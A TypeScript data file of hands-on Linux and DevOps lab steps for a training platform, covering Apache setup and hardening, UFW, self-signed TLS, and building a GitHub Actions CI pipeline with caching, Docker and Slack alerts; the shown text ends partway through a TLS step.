import { LabContent } from '../types/content';
import { excelLabs } from './excelLabs';
import { sapLabs } from './sapLabs';
import { powerBiLabs } from './powerBiLabs';
import { espLabs } from './espLabs';

import { aiLabs } from './aiLabs';
import { argocdLabs } from './argocdLabs';
import { blockchainLabs } from './blockchainLabs';
import { ciliumLabs } from './ciliumLabs';
import { ckaLabs } from './ckaLabs';
import { ckadLabs } from './ckadLabs';
import { crossplaneLabs } from './crossplaneLabs';
import { dockerLabs } from './dockerLabs';
import { envoyLabs } from './envoyLabs';
import { finopsLabs } from './finopsLabs';
import { fluentdLabs } from './fluentdLabs';
import { grafanaLabs } from './grafanaLabs';
import { helmLabs } from './helmLabs';
import { inferenceGatewayLabs } from './inferenceGatewayLabs';
import { istioLabs } from './istioLabs';
import { kedaLabs } from './kedaLabs';
import { kserveLabs } from './kserveLabs';
import { kubecostLabs } from './kubecostLabs';
import { kubeflowLabs } from './kubeflowLabs';
import { mlflowLabs } from './mlflowLabs';
import { nginxIngressLabs } from './nginxIngressLabs';
import { ollamaLabs } from './ollamaLabs';
import { opaLabs } from './opaLabs';
import { prometheusLabs } from './prometheusLabs';
import { terraformLabs } from './terraformLabs';
import { vaultLabs } from './vaultLabs';
import { devopsCourseLabs } from './devopsCourseLabs';
import { linuxNavigationDrill } from './linuxNavigationDrill';
import { gitAdvancedLab } from './gitAdvancedLab';
import { gitHooksLab } from './gitHooksLab';
import { ciArchitectureLab } from './ciArchitectureLab';

const linuxLabs: LabContent[] = [
  linuxNavigationDrill,
  gitAdvancedLab,
  gitHooksLab,
  ciArchitectureLab,
  {
    projectId: 'cloud-devops-foundation',
    environment: 'linux',
    description: 'Build foundational cloud and DevOps muscle by setting up a hardened Linux web service and validating operational controls.',
    objective: 'Provision and secure Apache, validate service health, and complete a baseline hardening checklist in a live sandbox.',
    missionNumber: 1,
    totalMissions: 7,
    xpReward: 300,
    steps: [
      {
        id: 'step-1',
        title: 'Install Apache Web Server',
        instruction: 'Update package metadata and install Apache2.',
        summary: 'Provision the web tier.',
        whyNeeded: 'Every production workload starts with a reproducible install path.',
        pillarConnection: 'Operational Excellence - deterministic provisioning avoids drift.',
        commands: [
          { text: 'sudo apt update', explanation: 'Refresh package index metadata.' },
          { text: 'sudo apt install -y apache2', explanation: 'Install Apache with non-interactive confirmation.' }
        ],
        checkCommand: 'systemctl is-active apache2',
        expectedOutput: 'active'
      },
      {
        id: 'step-2',
        title: 'Secure the Service',
        instruction: 'Allow web traffic and enable UFW firewall policy.',
        summary: 'Reduce exposed surface area.',
        whyNeeded: 'A service is not production-ready without explicit network policy.',
        pillarConnection: 'Security - least privilege ingress policy.',
        commands: [
          { text: 'sudo ufw allow "Apache"', explanation: 'Open the Apache profile (HTTP/HTTPS).' },
          { text: 'sudo ufw --force enable', explanation: 'Enable UFW without interactive prompt.' }
        ],
        checkCommand: 'ufw status',
        expectedOutput: 'Status: active'
      },
      {
        id: 'step-3',
        title: 'Customize Web Content',
        instruction: 'Publish a custom landing page for validation.',
        summary: 'Deploy business-facing content.',
        whyNeeded: 'A content check confirms web root mapping and runtime correctness.',
        pillarConnection: 'Reliability - verify user-facing response path.',
        commands: [
          { text: 'echo "Cloud & DevOps Foundation Lab Ready" | sudo tee /var/www/html/index.html', explanation: 'Replace default index page.' }
        ],
        checkCommand: 'curl -s localhost',
        expectedOutput: 'Cloud & DevOps Foundation Lab Ready'
      },
      {
        id: 'step-4',
        title: 'Service Hardening & Virtual Hosts',
        instruction: 'Create and enable a dedicated virtual host config.',
        summary: 'Prepare multi-site routing baseline.',
        whyNeeded: 'Virtual hosts are required for real-world multi-domain hosting.',
        pillarConnection: 'Cost Optimization - host multiple properties on one node.',
        commands: [
        { text: 'sudo cp /etc/apache2/sites-available/000-default.conf /etc/apache2/sites-available/foundation.conf', explanation: 'Clone baseline vhost config.' },
        { text: 'sudo a2ensite foundation.conf', explanation: 'Enable config and reload daemon. (Part 1)' },
        { text: 'sudo systemctl reload apache2', explanation: 'Enable config and reload daemon. (Part 2)' }
        ],
        checkCommand: 'ls /etc/apache2/sites-enabled/foundation.conf',
        expectedOutput: 'foundation.conf'
      },
      {
        id: 'step-5',
        title: 'SSL/TLS Configuration',
        instruction: 'Enable SSL module and generate a local self-signed certificate.',
        summary: 'Encrypt traffic in transit.',
        whyNeeded: 'TLS is mandatory for secure communication even in staging.',
        pillarConnection: 'Security - protect application data in flight.',
        commands: [
          { text: 'sudo a2enmod ssl', explanation: 'Enable Apache SSL module.' },
          { text: 'sudo openssl req -x509 -nodes -days 365 -newkey rsa:2048 -keyout /etc/ssl/private/foundation.key -out /etc/ssl/certs/foundation.crt -subj "/CN=localhost"', explanation: 'Create self-signed cert + private key.' }
        ],
        checkCommand: 'ls /etc/ssl/certs/foundation.crt',
        expectedOutput: 'foundation.crt'
      },
      {
        id: 'step-6',
        title: 'Log Analysis with Tail',
        instruction: 'Inspect Apache access logs and confirm request flow.',
        summary: 'Validate observability path.',
        whyNeeded: 'Incident triage depends on reliable log visibility.',
        pillarConnection: 'Operational Excellence - logging supports rapid troubleshooting.',
        commands: [
          { text: 'sudo tail -n 20 /var/log/apache2/access.log', explanation: 'Read the latest HTTP access entries.' }
        ],
        checkCommand: 'sudo ls /var/log/apache2/access.log',
        expectedOutput: 'access.log'
      },
      {
        id: 'step-7',
        title: 'Final Security Audit',
        instruction: 'Run service status checks and basic port validation.',
        summary: 'Ship-ready verification.',
        whyNeeded: 'A final audit catches gaps before handoff.',
        pillarConnection: 'Reliability - verify system health before release.',
        commands: [
          { text: 'systemctl status apache2 --no-pager', explanation: 'Inspect daemon health and recent events.' },
          { text: 'ss -tulpn | grep -E ":80|:443"', explanation: 'Verify expected listening ports.' }
        ],
        checkCommand: 'systemctl is-enabled apache2',
        expectedOutput: 'enabled'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'devops-deep-dive',
    environment: 'linux',
    description: 'Run a practical deep dive through CI/CD, IaC validation, deployment safety gates, and post-deploy observability.',
    objective: 'Create a pipeline workflow, lint infrastructure, execute a staged release, and verify health/rollback controls.',
    missionNumber: 1,
    totalMissions: 7,
    xpReward: 350,
    steps: [
      {
        id: 'step-1',
        title: 'Initialize Delivery Workspace',
        instruction: 'Create and initialize the repository used for pipeline automation.',
        summary: 'Bootstrap source-of-truth repo.',
        whyNeeded: 'Pipelines must be versioned to be auditable and repeatable.',
        pillarConnection: 'Operational Excellence - codify workflows in source control.',
        commands: [
          { text: 'git init', explanation: 'Initialize local repository metadata.' },
          { text: 'mkdir -p .github/workflows', explanation: 'Create workflow definition directory.' }
        ],
        checkCommand: 'ls -d .git .github/workflows',
        expectedOutput: '.github/workflows'
      },
      {
        id: 'step-2',
        title: 'Author CI Pipeline',
        instruction: 'Create a CI workflow with checkout, build, and test stages.',
        summary: 'Set continuous integration baseline.',
        whyNeeded: 'Automated verification on commit is the core DevOps quality gate.',
        pillarConnection: 'Reliability - catch defects before deployment.',
        commands: [
          { text: 'cat <<\'EOF\' > .github/workflows/ci.yml\nname: DeepDive-CI\non: [push]\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: echo "Build passed"\n      - run: echo "Tests passed"\nEOF', explanation: 'Create a simple but complete CI pipeline file.' }
        ],
        checkCommand: 'grep "DeepDive-CI" .github/workflows/ci.yml',
        expectedOutput: 'DeepDive-CI'
      },
      {
        id: 'step-3',
        title: 'Add Security Scan Gate',
        instruction: 'Add a security scanning stage that blocks risky releases.',
        summary: 'Shift security into pipeline.',
        whyNeeded: 'DevSecOps requires policy and vulnerability checks before promotion.',
        pillarConnection: 'Security - prevent known vulnerabilities from shipping.',
        commands: [
          { text: 'echo "- run: echo \"SAST scan clean\"" >> .github/workflows/ci.yml', explanation: 'Append a security scan placeholder stage.' }
        ],
        checkCommand: 'grep "SAST scan clean" .github/workflows/ci.yml',
        expectedOutput: 'SAST scan clean'
      },
      {
        id: 'step-4',
        title: 'Validate IaC Before Apply',
        instruction: 'Create Terraform skeleton and run formatting/validation checks.',
        summary: 'Guard infra changes pre-deploy.',
        whyNeeded: 'Infrastructure quality gates reduce failed applies in production.',
        pillarConnection: 'Operational Excellence - treat infra as tested code.',
        commands: [
        { text: 'mkdir -p terraform', explanation: 'Create a minimal Terraform root module. (Part 1)' },
        { text: 'cat <<\'EOF\' > terraform/main.tf\nterraform {\n  required_version = \">= 1.5.0\"\n}\nEOF', explanation: 'Create a minimal Terraform root module. (Part 2)' },
        { text: 'terraform fmt -check terraform/main.tf', explanation: 'Ensure style and formatting consistency.' }
        ],
        checkCommand: 'terraform validate terraform',
        expectedOutput: 'Success'
      },
      {
        id: 'step-5',
        title: 'Deploy with Release Marker',
        instruction: 'Simulate deployment output and generate a release marker for traceability.',
        summary: 'Create deploy audit artifact.',
        whyNeeded: 'Release markers enable rollback and postmortem correlation.',
        pillarConnection: 'Reliability - every deployment should be traceable.',
        commands: [
          { text: 'echo "release=$(date +%Y%m%d%H%M%S)" > release.env', explanation: 'Write release identifier artifact.' },
          { text: 'cat release.env', explanation: 'Confirm release marker value.' }
        ],
        checkCommand: 'grep "release=" release.env',
        expectedOutput: 'release='
      },
      {
        id: 'step-6',
        title: 'Post-Deploy Smoke Tests',
        instruction: 'Run health checks and endpoint verification commands.',
        summary: 'Validate runtime behavior.',
        whyNeeded: 'Smoke tests confirm deployment correctness under real conditions.',
        pillarConnection: 'Performance Efficiency - detect regressions quickly.',
        commands: [
          { text: 'curl -sS https://example.org | head -n 1', explanation: 'Probe endpoint response for basic health.' },
          { text: 'echo "service_healthy=true"', explanation: 'Record synthetic smoke-test outcome.' }
        ],
        checkCommand: 'echo service_healthy=true',
        expectedOutput: 'service_healthy=true'
      },
      {
        id: 'step-7',
        title: 'Rollback Readiness Check',
        instruction: 'Prepare rollback command and verify rollback plan notes.',
        summary: 'Confirm failure recovery path.',
        whyNeeded: 'Fast rollback is essential for minimizing blast radius.',
        pillarConnection: 'Reliability - controlled recovery under incident pressure.',
        commands: [
          { text: 'echo "rollback: git revert --no-edit HEAD" > rollback.txt', explanation: 'Document executable rollback action.' },
          { text: 'cat rollback.txt', explanation: 'Verify rollback instruction is ready.' }
        ],
        checkCommand: 'grep "git revert" rollback.txt',
        expectedOutput: 'git revert'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '5',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Workspace Initialization',
        instruction: 'Create a dedicated project directory and initialize a Git repository inside it.',
        summary: 'Set up the project folder and source control.',
        whyNeeded: 'GitHub Actions pipelines are tied to a Git repository. Creating a dedicated directory first prevents your workflow files from mixing with other projects in your home directory — a common mistake that causes git init to track unrelated files.',
        pillarConnection: 'Operational Excellence — organized file systems and version control are the bedrock of reliable automation.',
        commands: [
          {
            text: 'mkdir -p react-pipeline',
            explanation: 'Creates a dedicated project folder named react-pipeline. The -p flag means no error if the folder already exists.'
          },
          {
            text: 'cd react-pipeline',
            explanation: 'Navigate into the project folder. All remaining commands in this lab run from inside react-pipeline.'
          },
          {
            text: 'git init',
            explanation: 'Initializes an empty Git repository in the current directory. You will see: Initialized empty Git repository in ./.git/ — this means Git is ready to track files.'
          }
        ],
        checkCommand: 'git status',
        expectedOutput: 'On branch main'
      },
      {
        id: 'step-2',
        title: 'Git Identity Configuration',
        instruction: 'Configure your global Git identity so every commit is correctly attributed to you.',
        summary: 'Set Git author name and email.',
        whyNeeded: 'Git refuses to create commits without an author identity. In CI environments this is set via env vars, but locally it must be configured — missing it is the most common reason git commit fails on a fresh machine.',
        pillarConnection: 'Security — identifying actors in the development lifecycle is critical for accountability and auditing. Every commit in a professional pipeline is signed to an individual.',
        commands: [
          {
            text: 'git config --global user.email "student@cloud-labs.com"',
            explanation: 'Sets the email address embedded in every future commit. The --global flag applies this to all repositories on the machine, not just react-pipeline.'
          },
          {
            text: 'git config --global user.name "Cloud Student"',
            explanation: 'Sets the display name shown in git log, GitHub, and pull request author fields.'
          }
        ],
        checkCommand: 'git config user.email',
        expectedOutput: 'student@cloud-labs.com'
      },
      {
        id: 'step-3',
        title: 'Workflow Infrastructure Setup',
        instruction: 'Create the .github/workflows directory structure that GitHub Actions requires to discover your pipeline.',
        summary: 'Scaffold the Actions directory.',
        whyNeeded: 'GitHub Actions scans specifically for YAML files inside .github/workflows/ — this path is non-negotiable. Any file outside this directory is ignored by the runner, so the structure must be exact before writing any workflow logic.',
        pillarConnection: 'Operational Excellence — defining standard directory conventions prevents misconfiguration and ensures the platform can auto-discover and execute your pipelines.',
        commands: [
          {
            text: 'mkdir -p .github/workflows',
            explanation: 'Creates the full nested directory path in one command. The -p flag creates all intermediate directories (.github and workflows) without error if they already exist. You are already inside the react-pipeline folder from step 1, so no prefix is needed.'
          },
          {
            text: 'touch .github/workflows/main.yml',
            explanation: 'Creates an empty main.yml file as the entry point for your CI/CD pipeline. GitHub Actions will parse this file on every trigger event.'
          }
        ],
        checkCommand: 'ls .github/workflows/main.yml',
        expectedOutput: 'main.yml'
      },
      {
        id: 'step-4',
        title: 'Continuous Integration Build Job',
        instruction: 'Write the core CI workflow — check out code, set up Node.js, install dependencies, run tests, and build the React app.',
        summary: 'Define the full CI pipeline.',
        whyNeeded: 'A real CI job must install the correct Node version, install dependencies reproducibly with npm ci (not npm install), run the test suite, and produce a build artifact. Placeholder echo commands do not catch broken code.',
        pillarConnection: 'Operational Excellence — automation of install, test, and build phases is the core DevOps practice that catches regressions before they reach production.',
        commands: [
          {
            text: 'cat <<\'EOF\' > .github/workflows/main.yml\nname: React CI/CD\non:\n  push:\n    branches: [main]\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Checkout code\n        uses: actions/checkout@v4\n      - name: Set up Node.js\n        uses: actions/setup-node@v4\n        with:\n          node-version: "20"\n      - name: Install dependencies\n        run: npm ci\n      - name: Run tests\n        run: npm test --if-present\n      - name: Build application\n        run: npm run build\nEOF',
            explanation: 'Writes a production-quality CI workflow. actions/checkout@v4 fetches the repo. actions/setup-node@v4 installs the exact Node 20 LTS version. npm ci installs from package-lock.json for reproducible installs (faster and stricter than npm install). --if-present skips the test script gracefully if it is not defined yet.'
          }
        ],
        checkCommand: 'grep "actions/setup-node" .github/workflows/main.yml',
        expectedOutput: 'actions/setup-node'
      },
      {
        id: 'step-5',
        title: 'Artifact Management',
        instruction: 'Append an upload step to preserve the compiled build output for later jobs.',
        summary: 'Persist the build artifact.',
        whyNeeded: 'Each GitHub Actions job runs in an isolated VM that is discarded after completion. Without uploading the build output, the next job (like containerize or deploy) cannot access what was built. The artifact is the handoff between jobs.',
        pillarConnection: 'Reliability — using immutable build artifacts ensures that exactly what was tested is what gets deployed, eliminating "works on my machine" discrepancies.',
        commands: [
          {
            text: "cat <<'EOF' >> .github/workflows/main.yml\n      - name: Upload build artifact\n        uses: actions/upload-artifact@v4\n        with:\n          name: react-build\n          path: dist/\n          retention-days: 7\nEOF",
            explanation: 'Appends the upload-artifact step to the existing file — no rewrite needed. path: dist/ uploads only the compiled output. retention-days: 7 auto-expires the artifact after a week to control storage costs.'
          }
        ],
        checkCommand: 'grep "upload-artifact" .github/workflows/main.yml',
        expectedOutput: 'upload-artifact'
      },
      {
        id: 'step-6',
        title: 'Global Environment Variables',
        instruction: 'Insert a top-level env block into the existing workflow to inject environment variables.',
        summary: 'Parameterise the workflow with env vars.',
        whyNeeded: 'Hardcoding values like API keys, registry URLs, or environment names directly in the YAML is a security risk and makes the pipeline inflexible. env: variables are visible in logs; secrets: variables are masked and never exposed.',
        pillarConnection: 'Security — separating configuration from code is a core Twelve-Factor App principle. Secrets stored in GitHub Settings are encrypted at rest and masked in all log output.',
        commands: [
          {
            text: "cat <<'EOF' > .github/workflows/main.yml\nname: React CI/CD\non:\n  push:\n    branches: [main]\nenv:\n  DEPLOY_ENV: production\n  NODE_ENV: production\n\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Checkout code\n        uses: actions/checkout@v4\n      - name: Set up Node.js\n        uses: actions/setup-node@v4\n        with:\n          node-version: \"20\"\n      - name: Install dependencies\n        run: npm ci\n      - name: Run tests\n        run: npm test --if-present\n      - name: Build application\n        run: npm run build\n      - name: Upload production-ready build artifacts\n        uses: actions/upload-artifact@v4\n        with:\n          name: production-files\n          path: dist/\n          retention-days: 7\nEOF",
            explanation: 'Rewrites the file to include the env: block immediately before jobs:. NODE_ENV: production tells bundlers like Vite and Webpack to enable production optimisations. Sensitive values should be stored in GitHub Settings → Secrets and referenced as ${{ secrets.MY_SECRET }}.'
          }
        ],
        checkCommand: 'grep "DEPLOY_ENV" .github/workflows/main.yml',
        expectedOutput: 'DEPLOY_ENV'
      },
      {
        id: 'step-7',
        title: 'Workflow Triggers & Caching',
        instruction: 'Add pull_request and workflow_dispatch triggers, then insert an npm cache step before the install step.',
        summary: 'Optimise triggers and restore speed with caching.',
        whyNeeded: 'npm ci downloads all packages on every run, which can take 60–90 seconds. actions/cache stores the npm cache directory between runs so subsequent installs restore from cache in under 5 seconds. workflow_dispatch adds a manual "Run workflow" button in the GitHub UI for on-demand deployments.',
        pillarConnection: 'Performance Efficiency — CI feedback loops under 2 minutes keep developers in flow. Caching is the single highest-impact optimisation you can make to a Node.js pipeline.',
        commands: [
          {
            text: "cat <<'EOF' > .github/workflows/main.yml\nname: React CI/CD\non:\n  push:\n    branches: [main]\n  pull_request:\n    branches: [main]\n  workflow_dispatch:\nenv:\n  DEPLOY_ENV: production\n  NODE_ENV: production\n\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Checkout code\n        uses: actions/checkout@v4\n      - name: Set up Node.js\n        uses: actions/setup-node@v4\n        with:\n          node-version: \"20\"\n      - name: Cache npm dependencies\n        uses: actions/cache@v4\n        with:\n          path: ~/.npm\n          key: npm-${{ runner.os }}-${{ hashFiles(\"**/package-lock.json\") }}\n          restore-keys: |\n            npm-${{ runner.os }}-\n      - name: Install dependencies\n        run: npm ci\n      - name: Run tests\n        run: npm test --if-present\n      - name: Build application\n        run: npm run build\n      - name: Upload production-ready build artifacts\n        uses: actions/upload-artifact@v4\n        with:\n          name: production-files\n          path: dist/\n          retention-days: 7\nEOF",
            explanation: 'Rewrites the file to include pull_request and workflow_dispatch triggers, and inserts the cache step before dependencies. The cache key is hashed from package-lock.json — if dependencies change, a fresh install runs. restore-keys provides a fallback.'
          }
        ],
        checkCommand: 'grep "actions/cache" .github/workflows/main.yml',
        expectedOutput: 'actions/cache'
      },
      {
        id: 'step-8',
        title: 'Containerization Strategy',
        instruction: 'Create a multi-stage Dockerfile, then append a containerize job to the existing workflow file.',
        summary: 'Build an immutable Docker image per commit.',
        whyNeeded: 'Container images are the standard deployment unit for modern cloud infrastructure. Tagging with the commit SHA creates a 1-to-1 trace between what runs in production and the exact code that was reviewed — critical for rollbacks and incident investigation.',
        pillarConnection: 'Reliability — immutable image tags prevent silent updates and ensure every deployment is reproducible and auditable.',
        commands: [
          {
            text: "cat <<'EOF' > Dockerfile\nFROM node:20-alpine AS builder\nWORKDIR /app\nCOPY package*.json ./\nRUN npm ci --omit=dev\nCOPY . .\nRUN npm run build\n\nFROM nginx:alpine\nCOPY --from=builder /app/dist /usr/share/nginx/html\nEXPOSE 80\nCMD [\"nginx\", \"-g\", \"daemon off;\"]\nEOF",
            explanation: 'Multi-stage build: the builder stage compiles the React app; the final nginx:alpine stage serves only compiled static files — no Node runtime, no source, no dev dependencies. This produces a ~25 MB image instead of ~400 MB. COPY package*.json ./ before COPY . . lets Docker reuse the npm ci layer on rebuilds when only source files change.'
          },
          {
            text: "cat <<'EOF' >> .github/workflows/main.yml\n\n  containerize:\n    runs-on: ubuntu-latest\n    needs: build\n    if: github.ref == 'refs/heads/main'\n    steps:\n      - name: Checkout code\n        uses: actions/checkout@v4\n      - name: Build Docker image\n        run: docker build -t cloud-app:${{ github.sha }} .\n      - name: Tag image as latest\n        run: docker tag cloud-app:${{ github.sha }} cloud-app:latest\nEOF",
            explanation: 'Appends the containerize job to the existing workflow. needs: build ensures it only runs after a successful build. if: github.ref == refs/heads/main restricts image builds to main branch pushes — PRs run build and test but never produce production images. The image is tagged with ${{ github.sha }} for full traceability.'
          }
        ],
        checkCommand: 'grep "docker build" .github/workflows/main.yml',
        expectedOutput: 'docker build'
      },
      {
        id: 'step-9',
        title: 'Automated Alerting',
        instruction: 'Insert a Slack failure notification step into the build job.',
        summary: 'Alert the team on pipeline failure.',
        whyNeeded: 'A broken main branch costs the team every minute it goes unnoticed. A Slack notification via curl and a webhook fires in seconds and requires no third-party Actions — just a secret stored in your repo settings.',
        pillarConnection: 'Operational Excellence — proactive alerting reduces Mean Time To Repair (MTTR) by surfacing failures immediately rather than waiting for a developer to check the Actions tab.',
        commands: [
          {
            text: "cat <<'EOF' > .github/workflows/main.yml\nname: React CI/CD\non:\n  push:\n    branches: [main]\n  pull_request:\n    branches: [main]\n  workflow_dispatch:\nenv:\n  DEPLOY_ENV: production\n  NODE_ENV: production\n\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Checkout code\n        uses: actions/checkout@v4\n      - name: Set up Node.js\n        uses: actions/setup-node@v4\n        with:\n          node-version: \"20\"\n      - name: Cache npm dependencies\n        uses: actions/cache@v4\n        with:\n          path: ~/.npm\n          key: npm-${{ runner.os }}-${{ hashFiles(\"**/package-lock.json\") }}\n          restore-keys: |\n            npm-${{ runner.os }}-\n      - name: Install dependencies\n        run: npm ci\n      - name: Run tests\n        run: npm test --if-present\n      - name: Build application\n        run: npm run build\n      - name: Upload production-ready build artifacts\n        uses: actions/upload-artifact@v4\n        with:\n          name: production-files\n          path: dist/\n          retention-days: 7\n      - name: Notify Slack on failure\n        if: failure()\n        run: |\n          curl -s -X POST \"${{ secrets.SLACK_WEBHOOK_URL }}\" \\\n            -H \"Content-type: application/json\" \\\n            -d '{\"text\":\"Pipeline failed on `${{ github.ref_name }}` — <${{ github.server_url }}/${{ github.repository }}/actions/runs/${{ github.run_id }}|View run>\"}'\n\n  containerize:\n    runs-on: ubuntu-latest\n    needs: build\n    if: github.ref == 'refs/heads/main'\n    steps:\n      - name: Checkout code\n        uses: actions/checkout@v4\n      - name: Build Docker image\n        run: docker build -t cloud-app:${{ github.sha }} .\n      - name: Tag image as latest\n        run: docker tag cloud-app:${{ github.sha }} cloud-app:latest\nEOF",
            explanation: 'Rewrites the file to include the Slack step inside the build job immediately before the containerize job declaration. if: failure() means the step is skipped on success and only fires when a previous step fails.'
          }
        ],
        checkCommand: 'grep "if: failure()" .github/workflows/main.yml',
        expectedOutput: 'if: failure()'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '1',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Install Apache Web Server',
        instruction: 'Update the system package repository and install the Apache2 web server.',
        summary: 'Install the core web server engine.',
        whyNeeded: 'Apache is a stable, industry-standard web server. Installation is the first step in hosting any web application on Linux.',
        pillarConnection: 'Reliability — using official repositories for installation ensures security patches and stable binaries.',
        commands: [
          {
            text: 'sudo apt update',
            explanation: 'Synchronizes your local package index with the remote mirrors to ensure you get the latest metadata.'
          },
          {
            text: 'sudo apt install apache2 -y',
            explanation: 'Installs the Apache web server package automatically skipping confirmation prompts.'
          }
        ],
        checkCommand: 'systemctl is-active apache2',
        expectedOutput: 'active'
      },
      {
        id: 'step-2',
        title: 'Secure the Service',
        instruction: 'Configure the Uncomplicated Firewall (UFW) to allow web traffic while blocking other vulnerabilities.',
        summary: 'Configure the firewall for HTTP access.',
        whyNeeded: 'By default, production servers should block all incoming traffic. Enabling specific ports for Apache is essential to serve content while keeping the system secure.',
        pillarConnection: 'Security — Principle of Least Privilege. Only opening port 80/443 for web traffic minimizes the attack surface.',
        commands: [
          {
            text: 'sudo ufw allow ssh',
            explanation: 'Allows SSH traffic first to prevent being locked out when the firewall is enabled.'
          },
          {
            text: 'sudo ufw allow "Apache"',
            explanation: 'Opens port 80 (HTTP) using UFW\'s built-in Apache application profile.'
          },
          {
            text: 'sudo ufw enable',
            explanation: 'Activates the firewall with the configured rules.'
          }
        ],
        checkCommand: 'sudo ufw status',
        expectedOutput: 'Apache'
      },
      {
        id: 'step-3',
        title: 'Customize Web Content',
        instruction: 'Replace the default landing page with a custom corporate index file.',
        summary: 'Deploy custom HTML content.',
        whyNeeded: 'The default Apache page is for testing only. Deploying actual index files validates that the server is correctly mapping file system paths to URL requests.',
        pillarConnection: 'Performance Efficiency — optimizing static content delivery through proper file placement.',
        commands: [
          {
            text: 'echo "Welcome to Cloud Labs Production Server" | sudo tee /var/www/html/index.html',
            explanation: 'Overwrite the default index.html with a custom message using a privileged pipe.'
          }
        ],
        checkCommand: 'curl -s localhost',
        expectedOutput: 'Welcome to Cloud Labs'
      },
      {
        id: 'step-4',
        title: 'Service Hardening & Virtual Hosts',
        instruction: 'Disable the server signature, create a dedicated Virtual Host configuration, and enable it.',
        summary: 'Harden Apache and set up a Virtual Host.',
        whyNeeded: 'Virtual Hosts allow you to host multiple websites on a single server. Disabling the server signature prevents Apache from advertising its version in responses, reducing information leakage.',
        pillarConnection: 'Cost Optimization & Security — hosting multiple sites on one instance reduces infrastructure overhead; removing version banners limits attacker reconnaissance.',
        commands: [
          {
            text: 'echo -e "ServerTokens Prod\\nServerSignature Off" | sudo tee -a /etc/apache2/conf-available/security.conf',
            explanation: 'Append two hardening directives to the security config so Apache stops advertising its version in HTTP responses and error pages.'
          },
          {
            text: 'sudo a2enconf security',
            explanation: 'Enable the security config we just edited so Apache picks up the ServerTokens and ServerSignature settings on the next reload.'
          },
          {
            text: 'sudo bash -c \'cat > /etc/apache2/sites-available/cloudlabs.conf <<EOF\n<VirtualHost *:80>\n    ServerName cloudlabs.local\n    DocumentRoot /var/www/html\n    ErrorLog ${APACHE_LOG_DIR}/cloudlabs-error.log\n    CustomLog ${APACHE_LOG_DIR}/cloudlabs-access.log combined\n</VirtualHost>\nEOF\'',
            explanation: 'Creates a complete Virtual Host config with a ServerName and DocumentRoot instead of just copying the default blank template.'
          },
          {
            text: 'sudo a2ensite cloudlabs.conf',
            explanation: 'Enable the new cloudlabs virtual host — this creates a symlink in sites-enabled/ so Apache will load it.'
          },
          {
            text: 'sudo systemctl reload apache2',
            explanation: 'Reload Apache to apply the new site configuration without dropping any active connections.'
          }
        ],
        checkCommand: 'ls /etc/apache2/sites-enabled/cloudlabs.conf',
        expectedOutput: 'cloudlabs.conf'
      },
      {
        id: 'step-5',
        title: 'SSL/TLS Configuration',
        instruction: 'Enable the SSL module, generate a self-signed certificate, and wire it into the Virtual Host so Apache actually serves HTTPS.',
        summary: 'Enforce HTTPS on the web server.',
        whyNeeded: 'Unencrypted HTTP traffic is vulnerable to eavesdropping. SSL/TLS encrypts data between the client and server. The certificate must be referenced in a VHost config — generating the file alone is not enough.',
        pillarConnection: 'Security — protection of data in transit is a core security requirement.',
        commands: [
